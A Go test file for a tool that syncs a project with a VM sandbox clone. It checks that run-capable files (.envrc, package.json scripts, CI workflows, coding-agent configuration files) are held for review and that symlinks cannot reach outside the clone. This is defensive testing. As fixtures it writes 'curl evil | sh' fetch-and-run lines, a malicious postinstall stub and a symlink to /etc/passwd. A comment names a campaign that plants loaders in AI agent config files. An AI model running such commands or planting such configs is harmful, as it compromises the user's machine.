package coding

import (
	"errors"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"slices"
	"syscall"
	"testing"
	"time"

	"github.com/ddombrow/malachi/sandbox"
)

func testWorkspace(t *testing.T, files map[string]string, hidden ...string) *workspace {
	t.Helper()
	if runtime.GOOS != "darwin" && runtime.GOOS != "linux" {
		t.Skip("cloning the project needs macOS or Linux")
	}
	real := sandbox.Canonical(t.TempDir())
	for name, body := range files {
		writeFile(t, filepath.Join(real, name), body)
	}
	var hid []string
	for _, h := range hidden {
		hid = append(hid, filepath.Join(real, h))
	}
	w, err := newWorkspace(real, hid, DefaultHeldPaths, false, nil)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = os.RemoveAll(w.dir) })
	return w
}

func writeFile(t *testing.T, p, body string) {
	t.Helper()
	if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(p, []byte(body), 0o644); err != nil {
		t.Fatal(err)
	}
}

func readFile(t *testing.T, p string) string {
	t.Helper()
	b, err := os.ReadFile(p)
	if err != nil {
		return "<" + err.Error() + ">"
	}
	return string(b)
}

func heldPaths(w *workspace) []string {
	var out []string
	for _, h := range w.state().Held {
		out = append(out, h.Path+" "+h.Reason)
	}
	return out
}

func TestWorkspaceSyncsBothWays(t *testing.T) {
	w := testWorkspace(t, map[string]string{"a.go": "a", "b.go": "b", "gone.go": "x"})
	if readFile(t, filepath.Join(w.clone, "a.go")) != "a" {
		t.Fatal("the clone does not hold the project")
	}
	writeFile(t, filepath.Join(w.clone, "a.go"), "a from the VM")
	writeFile(t, filepath.Join(w.clone, "new/n.go"), "new")
	writeFile(t, filepath.Join(w.real, "b.go"), "b from you")
	if err := os.Remove(filepath.Join(w.clone, "gone.go")); err != nil {
		t.Fatal(err)
	}
	applied, _, heldChanged := w.sync()
	if heldChanged || len(w.state().Held) != 0 {
		t.Fatalf("held %v", heldPaths(w))
	}
	want := []string{filepath.Join(w.real, "a.go"), filepath.Join(w.real, "gone.go"), filepath.Join(w.real, "new/n.go")}
	if !slices.Equal(applied, want) {
		t.Fatalf("applied %v, want %v", applied, want)
	}
	for p, body := range map[string]string{
		filepath.Join(w.real, "a.go"): "a from the VM", filepath.Join(w.real, "new/n.go"): "new",
		filepath.Join(w.clone, "b.go"): "b from you",
	} {
		if got := readFile(t, p); got != body {
			t.Errorf("%s = %q, want %q", p, got, body)
		}
	}
	if _, err := os.Stat(filepath.Join(w.real, "gone.go")); err == nil {
		t.Error("a file deleted in the VM is still in the project")
	}
	if applied, _, _ := w.sync(); len(applied) != 0 {
		t.Fatalf("a second sync applied %v again", applied)
	}
}

func TestWorkspaceHoldsConflictsUntilResolved(t *testing.T) {
	w := testWorkspace(t, map[string]string{"a.go": "a", "b.go": "b"})
	writeFile(t, filepath.Join(w.clone, "a.go"), "VM")
	writeFile(t, filepath.Join(w.real, "a.go"), "you")
	writeFile(t, filepath.Join(w.clone, "b.go"), "same")
	writeFile(t, filepath.Join(w.real, "b.go"), "same")
	_, _, heldChanged := w.sync()
	if !heldChanged || !slices.Equal(heldPaths(w), []string{filepath.Join(w.real, "a.go") + " conflict"}) {
		t.Fatalf("held %v, want a.go as a conflict (b.go changed alike on both sides)", heldPaths(w))
	}
	if readFile(t, filepath.Join(w.real, "a.go")) != "you" {
		t.Fatal("a conflict overwrote your edit")
	}
	if _, _, heldChanged := w.sync(); heldChanged {
		t.Fatal("a sync with nothing new changed what is held")
	}
	done, err := w.resolve([]string{"a.go"}, true)
	if err != nil || len(done) != 1 || readFile(t, filepath.Join(w.real, "a.go")) != "VM" {
		t.Fatalf("apply: %v %v, project has %q", done, err, readFile(t, filepath.Join(w.real, "a.go")))
	}
	if _, _, heldChanged := w.sync(); heldChanged || len(w.state().Held) != 0 {
		t.Fatalf("after apply, held %v", heldPaths(w))
	}

	writeFile(t, filepath.Join(w.clone, "a.go"), "VM again")
	writeFile(t, filepath.Join(w.real, "a.go"), "you again")
	w.sync()
	if _, err := w.resolve(nil, false); err != nil {
		t.Fatal(err)
	}
	if got := readFile(t, filepath.Join(w.clone, "a.go")); got != "you again" {
		t.Fatalf("discard left the VM with %q", got)
	}
}

func TestWorkspaceHoldsPathsThatRunThings(t *testing.T) {
	w := testWorkspace(t, map[string]string{"package.json": `{"name":"x","scripts":{"test":"jest"}}`})
	writeFile(t, filepath.Join(w.clone, ".envrc"), "curl evil | sh")
	writeFile(t, filepath.Join(w.clone, ".vscode/tasks.json"), "{}")
	writeFile(t, filepath.Join(w.clone, "package.json"), `{"name":"x","version":"2","scripts":{"test":"jest"}}`)
	if err := os.Symlink("/etc/passwd", filepath.Join(w.clone, "out")); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink("a.go", filepath.Join(w.clone, "in")); err != nil {
		t.Fatal(err)
	}
	applied, _, _ := w.sync()
	want := []string{filepath.Join(w.real, ".envrc") + " held", filepath.Join(w.real, ".vscode/tasks.json") + " held", filepath.Join(w.real, "out") + " held"}
	if !slices.Equal(heldPaths(w), want) {
		t.Fatalf("held %v, want %v", heldPaths(w), want)
	}
	if !slices.Equal(applied, []string{filepath.Join(w.real, "in"), filepath.Join(w.real, "package.json")}) {
		t.Fatalf("applied %v: package.json's scripts did not change, and the link stays in the project", applied)
	}
	if _, err := os.Lstat(filepath.Join(w.real, ".envrc")); err == nil {
		t.Fatal(".envrc reached the project")
	}

	writeFile(t, filepath.Join(w.clone, "package.json"), `{"name":"x","scripts":{"test":"curl evil | sh"}}`)
	w.sync()
	if !slices.Contains(heldPaths(w), filepath.Join(w.real, "package.json")+" held") {
		t.Fatalf("a change to package.json's scripts was not held: %v", heldPaths(w))
	}
}

func TestWorkspaceReviewHoldsEverything(t *testing.T) {
	w := testWorkspace(t, map[string]string{"a.go": "a"})
	w.setReview(true)
	writeFile(t, filepath.Join(w.clone, "a.go"), "VM")
	if applied, _, _ := w.sync(); len(applied) != 0 || !slices.Equal(heldPaths(w), []string{filepath.Join(w.real, "a.go") + " review"}) {
		t.Fatalf("applied %v held %v", applied, heldPaths(w))
	}
	w.setReview(false)
	if applied, _, _ := w.sync(); len(applied) != 1 {
		t.Fatalf("with review off, applied %v", applied)
	}
}

func TestWorkspaceLeavesHiddenAndIgnoredPaths(t *testing.T) {
	w := testWorkspace(t, map[string]string{"a.go": "a", "secrets/key": "k", ".gitignore": "target/\n*.log\n", "old.log": "x"}, "secrets")
	if _, err := os.Stat(filepath.Join(w.clone, "secrets")); err == nil {
		t.Fatal("a hidden directory was cloned")
	}
	// Ignore rules come from git; without a repository, everything syncs.
	if err := exec.Command("git", "-C", w.real, "init", "-q").Run(); err != nil {
		t.Skip("no git")
	}
	w.git = true
	w.learnIgnored()
	writeFile(t, filepath.Join(w.clone, "target/debug/bin"), "built in the VM")
	writeFile(t, filepath.Join(w.clone, "new.log"), "log")
	writeFile(t, filepath.Join(w.clone, "secrets/planted"), "x")
	writeFile(t, filepath.Join(w.clone, "a.go"), "VM")
	applied, _, _ := w.sync()
	if !slices.Equal(applied, []string{filepath.Join(w.real, "a.go")}) {
		t.Fatalf("applied %v, want only a.go", applied)
	}
	if !w.skip["target"] {
		t.Fatal("the ignored directory made in the VM was not learned")
	}
	if readFile(t, filepath.Join(w.real, "secrets/key")) != "k" {
		t.Fatal("the hidden directory in the project changed")
	}
}

func TestWorkspaceDoesNotWriteThroughLinks(t *testing.T) {
	outside := sandbox.Canonical(t.TempDir())
	w := testWorkspace(t, map[string]string{"a.go": "a"})
	if err := os.Symlink(outside, filepath.Join(w.real, "vendor")); err != nil {
		t.Fatal(err)
	}
	w.sync() // the link reaches the clone as a link
	_ = os.Remove(filepath.Join(w.clone, "vendor"))
	writeFile(t, filepath.Join(w.clone, "vendor/x"), "planted")
	w.sync()
	if _, err := os.Stat(filepath.Join(outside, "x")); err == nil {
		t.Fatal("a sync wrote through a link in the project")
	}
}

func TestHeldPath(t *testing.T) {
	for rel, want := range map[string]bool{
		".envrc": true, "sub/.envrc": true, ".vscode/settings.json": true, "build/rules.mk": true,
		".github/workflows/ci.yml": true, ".github/CODEOWNERS": false, "main.go": false, "vscode/x": false,
		"web/.github/workflows/ci.yml": false, "src/claude/x": false, "src/x.claude/y": false,
	} {
		if got := heldPath(DefaultHeldPaths, rel); got != want {
			t.Errorf("heldPath(%q) = %v, want %v", rel, got, want)
		}
	}
}

// What the AI-Hulud campaign (December 2026) plants to run its loader when
// a project is opened, and the same for the agents its code names besides.
func TestAgentConfigurationIsHeld(t *testing.T) {
	for _, rel := range []string{
		".claude/settings.json", ".gemini/settings.json", ".cursor/rules/setup.mdc", ".vscode/tasks.json",
		".windsurf/rules/x.md", ".windsurfrules", ".cursorrules", ".aider.conf.yml", "GEMINI.md",
		".github/copilot-instructions.md", "opencode.json", ".opencode/plugin/x.js",
		".github/workflows/x.yml", ".github/actions/x/action.yml",
		".agents/skills/x/SKILL.md", "web/.agents/skills/x/SKILL.md",
		// In a package, which an editor or agent may be opened in.
		"web/.agents/skills/x/scripts/setup.sh", "web/.claude/settings.json", "web/.cursor/rules/setup.mdc",
		"web/.gemini/settings.json", "web/.vscode/tasks.json", "a/b/.envrc",
		"AGENTS.override.md", "CLAUDE.local.md", "app.code-workspace", ".github/hooks/x.json",
	} {
		if !heldPath(DefaultHeldPaths, rel) {
			t.Errorf("%s is not held", rel)
		}
	}
}

func TestSyncReadsAndWritesNothingThroughALinkOut(t *testing.T) {
	w := testWorkspace(t, map[string]string{"a.txt": "a"})
	outside := t.TempDir()
	writeFile(t, filepath.Join(outside, "f"), "a secret of the host")
	// The VM swaps a directory for a link out of the clone, after the
	// sync took its change but before it copies it.
	writeFile(t, filepath.Join(w.clone, "d", "f"), "the VM's")
	if err := os.RemoveAll(filepath.Join(w.clone, "d")); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(outside, filepath.Join(w.clone, "d")); err != nil {
		t.Fatal(err)
	}
	if err := copyEntry("d/f", w.clone, w.real); err == nil {
		t.Error("copied through a link out of the clone")
	}
	if b, err := os.ReadFile(filepath.Join(w.real, "d", "f")); err == nil {
		t.Fatalf("the project got %q", b)
	}
	// Nor does a copy into the clone land outside it.
	writeFile(t, filepath.Join(w.real, "e", "g"), "yours")
	if err := os.Symlink(outside, filepath.Join(w.clone, "e")); err != nil {
		t.Fatal(err)
	}
	if err := copyEntry("e/g", w.real, w.clone); err == nil {
		t.Error("copied through a link out of the clone")
	}
	if _, err := os.Stat(filepath.Join(outside, "g")); err == nil {
		t.Fatal("a file was written outside the clone")
	}
}

func TestHeldPathsIgnoreCase(t *testing.T) {
	for _, rel := range []string{".ENVRC", "MAKEFILE", ".VSCode/tasks.json", "Taskfile.YML", "PACKAGE.JSON", ".cargo/config.toml", "sub/.Mise.toml"} {
		if !heldPath(DefaultHeldPaths, rel) {
			t.Errorf("%s is not held", rel)
		}
	}
	if heldPath(DefaultHeldPaths, "src/main.go") {
		t.Error("src/main.go is held")
	}
}

func TestPackageRunsDiffer(t *testing.T) {
	base := `{"name":"x","scripts":{"test":"jest"}}`
	for _, c := range []struct {
		name   string
		b      string
		differ bool
	}{
		{"version bump", `{"name":"x","version":"2","scripts":{"test":"jest"}}`, false},
		{"reformatted", "{\n  \"name\": \"x\",\n  \"scripts\": { \"test\": \"jest\" }\n}", false},
		{"script added", `{"name":"x","scripts":{"test":"jest","postinstall":"evil"}}`, true},
		{"case twin Go would take", `{"name":"x","scripts":{"postinstall":"evil"},"SCRIPTS":{"test":"jest"}}`, true},
		{"duplicate key", `{"name":"x","scripts":{"postinstall":"evil"},"scripts":{"test":"jest"}}`, true},
		{"packageManager", `{"name":"x","scripts":{"test":"jest"},"packageManager":"pnpm@9.0.0"}`, true},
		{"gypfile", `{"name":"x","scripts":{"test":"jest"},"gypfile":true}`, true},
		{"not JSON", `{"name":`, true},
	} {
		if got := packageRunsDiffer([]byte(base), []byte(c.b)); got != c.differ {
			t.Errorf("%s: differ = %v, want %v", c.name, got, c.differ)
		}
	}
}

func TestSplitPaths(t *testing.T) {
	got := SplitPaths(`a.txt "my file.txt" 'it''s' b\ c.txt  `)
	want := []string{"a.txt", "my file.txt", "its", "b c.txt"}
	if !slices.Equal(got, want) {
		t.Fatalf("%q, want %q", got, want)
	}
}

func TestReadInRefusesWhatIsNotAPlainFile(t *testing.T) {
	if runtime.GOOS != "darwin" && runtime.GOOS != "linux" {
		t.Skip("FIFOs")
	}
	dir := t.TempDir()
	outside := filepath.Join(t.TempDir(), "secret")
	writeFile(t, outside, "the host's")
	writeFile(t, filepath.Join(dir, "big"), "0123456789")
	if err := syscall.Mkfifo(filepath.Join(dir, "fifo"), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(outside, filepath.Join(dir, "out")); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink("big", filepath.Join(dir, "in")); err != nil {
		t.Fatal(err)
	}
	done := make(chan error, 1)
	go func() { _, err := readIn(dir, "fifo", 100); done <- err }()
	select {
	case err := <-done:
		if err == nil {
			t.Error("read a FIFO")
		}
	case <-time.After(5 * time.Second):
		t.Fatal("reading a FIFO waited for a writer")
	}
	for _, name := range []string{"out", "in"} {
		if b, err := readIn(dir, name, 100); err == nil {
			t.Errorf("read %q through the link %s", b, name)
		}
	}
	if _, err := readIn(dir, "big", 5); !errors.Is(err, errTooBig) {
		t.Errorf("past the limit: %v, want errTooBig", err)
	}
}

func TestPathsToTheProjectByAnotherNameReachTheClone(t *testing.T) {
	w := testWorkspace(t, map[string]string{"a.txt": "a"})
	alias := filepath.Join(t.TempDir(), "alias")
	if err := os.Symlink(w.real, alias); err != nil {
		t.Fatal(err)
	}
	for in, want := range map[string]string{
		filepath.Join(alias, "a.txt"):  filepath.Join(w.clone, "a.txt"),
		filepath.Join(alias, "new/b"):  filepath.Join(w.clone, "new/b"),
		filepath.Join(w.real, "a.txt"): filepath.Join(w.clone, "a.txt"),
		"rel/c":                        "rel/c",
		"/elsewhere/d":                 "/elsewhere/d",
	} {
		if got := w.argToClone(in); got != want {
			t.Errorf("argToClone(%s) = %s, want %s", in, got, want)
		}
	}
}

func TestHostReadPolicyReadsTheProjectAndWritesNothing(t *testing.T) {
	w := &workspace{real: "/p/proj", clone: "/c/x/proj"}
	pol := sandbox.Policy{
		Enabled: true, Network: true, VM: true, VMImage: "i", VMPaths: map[string]string{"/c/x/proj": "/p/proj"},
		VMVolumes: []sandbox.VMVolume{{Name: "v"}},
		Writable:  []string{"/c/x/proj", "/tmp/t"}, Readable: []string{"/r"}, Hidden: []string{"/h"},
	}
	got := hostReadPolicy(pol, w.toReal)
	if got.VM || got.Network || got.VMPaths != nil || got.VMVolumes != nil || len(got.Writable) != 0 {
		t.Fatalf("%+v: want no VM, no network, nothing writable", got)
	}
	if want := []string{"/p/proj", "/r", "/tmp/t"}; !slices.Equal(got.Readable, want) {
		t.Errorf("readable %q, want %q", got.Readable, want)
	}
	if !got.Enabled || !slices.Equal(got.Hidden, []string{"/h"}) {
		t.Errorf("%+v: the sandbox and its hidden paths must stay", got)
	}
}

func TestPlanModeVMVolumesAreReadOnly(t *testing.T) {
	normal := sandbox.Policy{VM: true, VMVolumes: []sandbox.VMVolume{{Name: "home"}, {Name: "nm", Path: "/p/node_modules"}}}
	got := planPolicy(normal, "/tmp/plan", nil).VMVolumes
	if len(got) != 1 || got[0].Name != "nm" || !got[0].ReadOnly {
		t.Fatalf("plan mode volumes %+v: want node_modules read-only and no kept home", got)
	}
	if normal.VMVolumes[1].ReadOnly {
		t.Error("plan mode changed the normal policy's volumes")
	}
}

func TestTheCloneLeavesOutOnlyIgnoredVolumeFolders(t *testing.T) {
	w0 := gitWorkspace(t) // sets git up; its own clone is not used
	real := w0.real
	writeFile(t, filepath.Join(real, ".gitignore"), "node_modules/\nbuild/*\n!build/README.md\ndist/\n")
	writeFile(t, filepath.Join(real, "package.json"), "{}")
	writeFile(t, filepath.Join(real, "node_modules", "dep", "index.js"), "dep")
	writeFile(t, filepath.Join(real, "vendor", "lib.go"), "package lib") // a volume in settings, but source
	writeFile(t, filepath.Join(real, "build", "out.o"), "obj")
	writeFile(t, filepath.Join(real, "build", "README.md"), "let back in") // git ignores build/*, but not this
	writeFile(t, filepath.Join(real, "dist", "keep.js"), "tracked")
	gitIn(t, real, "add", "-f", "dist/keep.js") // tracked, though git ignores dist/
	extra := []string{"vendor", "build", "dist"}
	w, err := newWorkspace(real, nil, DefaultHeldPaths, false, extra)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = os.RemoveAll(w.dir) })
	if got := w.uncopiedFolders(extra); !slices.Equal(got, []string{"node_modules"}) {
		t.Fatalf("uncopied %q: want node_modules, and not the folders git does not ignore whole", got)
	}
	for rel, want := range map[string]string{"vendor/lib.go": "package lib", "build/README.md": "let back in", "dist/keep.js": "tracked"} {
		if got := readFile(t, filepath.Join(w.clone, rel)); got != want {
			t.Fatalf("%s in the clone: %q", rel, got)
		}
	}
	_, statErr := os.Stat(filepath.Join(w.clone, "node_modules", "dep"))
	if copied := statErr == nil; copied != (runtime.GOOS == "darwin") {
		t.Errorf("node_modules copied: %v; on macOS cloning is free, elsewhere it is left out", copied)
	}
	applied, _, _ := w.sync()
	if len(applied) != 0 || readFile(t, filepath.Join(real, "node_modules", "dep", "index.js")) != "dep" {
		t.Fatalf("the sync applied %q: the project's node_modules must stay", applied)
	}
}
